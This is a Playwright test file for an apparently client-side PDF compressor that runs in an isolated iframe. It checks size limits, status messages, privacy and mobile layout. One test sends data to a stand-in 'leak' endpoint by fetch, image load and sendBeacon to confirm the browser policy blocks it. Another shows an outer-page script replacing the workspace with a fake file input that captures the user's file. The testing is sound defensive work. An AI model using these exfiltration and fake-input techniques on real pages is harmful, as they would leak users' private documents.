import { readFile } from 'node:fs/promises';
import { PDFDocument } from '@cantoo/pdf-lib';
import { expect, test } from '@playwright/test';
import { compress, finish, generated } from './helpers';

const WORKSPACE = 'http://localhost:4174';

test.beforeEach(async ({ page }) => { await page.goto('/'); });

test('compresses and downloads a file that meets the limit', async ({ page }) => {
  // WebKit's JPEG encoder needs about 207 KB here, where Edge needs 172 KB.
  const { bytes, status, fileName } = await compress(page, 'letter', 250);
  expect(bytes, status).not.toBeNull();
  expect(bytes!.length).toBeLessThanOrEqual(250_000);
  expect(fileName).toBe('letter-compressed.pdf');
  expect((await PDFDocument.load(bytes!)).getPageCount()).toBe(1);
});

test('leaves a file alone when it already fits', async ({ page }) => {
  const { status, bytes } = await compress(page, 'text-only', 5000);
  expect(status).toContain('already within the limit');
  expect(bytes).toBeNull();
});

test('asks before turning text into images, and admits when a target is impossible', async ({ page }) => {
  const first = await compress(page, 'text-only', 20);
  expect(first.bytes).toBeNull();
  expect(first.status).toContain('no longer be selectable');
  await page.frameLocator('#workspace').locator('#flatten').click();
  const second = await finish(page);
  expect(second.bytes).toBeNull();
  expect(second.status).toContain('Split the file');
});

test('can turn pages into images when asked', async ({ page }) => {
  // One page of drawn content cannot shrink by itself, but its picture can.
  const doc = await PDFDocument.create();
  const sheet = doc.addPage([595, 842]);
  for (let i = 0; i < 9000; i++) {
    const x = (i * 7919) % 595, y = (i * 104729) % 842;
    sheet.drawLine({ start: { x, y }, end: { x: x + 1.37 + (i % 13) / 7, y }, thickness: 0.3 });
  }
  const buffer = Buffer.from(await doc.save());
  const frame = page.frameLocator('#workspace');
  await frame.locator('#file').setInputFiles({ name: 'drawing.pdf', mimeType: 'application/pdf', buffer });
  const limit = Math.floor(buffer.length / 1000) - 5;
  await frame.locator('#target').fill('20');
  await frame.locator('#run').click();
  const first = await finish(page);
  expect(first.status, `${limit}`).toContain('no longer be selectable');
  await frame.locator('#flatten').click();
  const second = await finish(page);
  // Either outcome is honest; it must not crash or offer an oversized file.
  if (second.bytes) expect(second.bytes.length).toBeLessThanOrEqual(20_000);
  else expect(second.status).toContain('Split the file');
});

test('explains locked and damaged files', async ({ page }) => {
  expect((await compress(page, 'locked', 20)).status).toMatch(/password-protected|already/);
  expect((await compress(page, 'damaged', 20)).status).toContain('damaged');
});

test('sends no document data over the network', async ({ page }) => {
  const requests: { url: string; method: string; body: string | null }[] = [];
  page.context().on('request', (r) => requests.push({ url: r.url(), method: r.method(), body: r.postData() }));
  await compress(page, 'letter', 200);
  await compress(page, 'text-only', 20);
  await page.frameLocator('#workspace').locator('#flatten').click();
  await finish(page);
  const remote = requests.filter((r) => !/^(blob|data|edge):/.test(r.url)); // edge: is the browser's own download panel.
  expect(remote.length).toBeGreaterThan(0);
  for (const request of remote) {
    expect(request.method).toBe('GET');
    expect(request.body).toBeNull();
    expect(request.url).toMatch(/^http:\/\/localhost:4174\/[\w./-]*$/); // No query strings to hide data in.
  }
});

test('the outer page cannot read the workspace', async ({ page }) => {
  await compress(page, 'letter', 200);
  const seen = await page.evaluate(() => {
    const frame = document.querySelector<HTMLIFrameElement>('#workspace')!;
    const attempt = (read: () => unknown) => {
      try { return read() ?? null; } catch (error) { return (error as Error).name; }
    };
    return {
      contentDocument: frame.contentDocument,
      document: attempt(() => frame.contentWindow!.document),
      storage: attempt(() => frame.contentWindow!.localStorage),
    };
  });
  expect(seen).toEqual({ contentDocument: null, document: 'SecurityError', storage: 'SecurityError' });
});

test('the workspace browser policy blocks sending data elsewhere', async ({ page }) => {
  const inner = page.frames().find((f) => f.url().startsWith(WORKSPACE))!;
  const received: string[] = [];
  await page.context().route('**/leak*', (route) => { received.push(route.request().url()); return route.fulfill({ body: '' }); });
  const outcome = await inner.evaluate(async () => {
    const target = 'http://localhost:4173/leak';
    const fetched = await fetch(target, { method: 'POST', body: 'x', mode: 'no-cors' }).then(() => 'sent', () => 'blocked');
    const image = await new Promise((done) => {
      const img = new Image();
      img.onload = () => done('sent');
      img.onerror = () => done('blocked');
      img.src = `${target}.png`;
    });
    navigator.sendBeacon(target, 'x');
    return { fetched, image };
  });
  await page.waitForTimeout(500);
  expect(outcome).toEqual({ fetched: 'blocked', image: 'blocked' });
  expect(received).toEqual([]);
});

test('KNOWN LIMIT: an outer-page script can replace the workspace with a fake', async ({ page }) => {
  // Isolation protects the real workspace. It cannot stop a malicious ad script from swapping it out.
  await page.evaluate(() => {
    const fake = document.createElement('input');
    fake.type = 'file';
    fake.id = 'fake';
    document.querySelector('#workspace')!.replaceWith(fake);
  });
  await page.locator('#fake').setInputFiles(generated('letter.pdf'));
  const stolen = await page.locator('#fake').evaluate((e) => (e as HTMLInputElement).files![0].size);
  expect(stolen).toBe((await readFile(generated('letter.pdf'))).length);
});

test('asks for a size limit instead of assuming one', async ({ page }) => {
  const frame = page.frameLocator('#workspace');
  await frame.locator('#file').setInputFiles(generated('letter.pdf'));
  await frame.locator('#run').click();
  await expect(frame.locator('#status')).toContainText('Enter the maximum size');
  await expect(frame.locator('#download')).toBeHidden();
});

test('a wide file picker does not push content past the padding', async ({ page }) => {
  // Android draws a wider file picker than desktop browsers. Seen on a realme C30s.
  const overhang = await page.frameLocator('#workspace').locator('main').evaluate((main) => {
    main.style.width = '328px';
    (main.querySelector('#file') as HTMLElement).style.fontSize = '30px';
    const limit = main.getBoundingClientRect().right - parseFloat(getComputedStyle(main).paddingRight);
    return Math.max(...[...main.children].map((child) => child.getBoundingClientRect().right)) - limit;
  });
  expect(overhang).toBeLessThanOrEqual(0);
});

test('fits a phone screen without sideways scrolling', async ({ page }) => {
  const inner = page.frames().find((f) => f.url().startsWith(WORKSPACE))!;
  for (const frame of [page.mainFrame(), inner]) {
    expect(await frame.evaluate(() => document.documentElement.scrollWidth - innerWidth)).toBeLessThanOrEqual(0);
  }
});
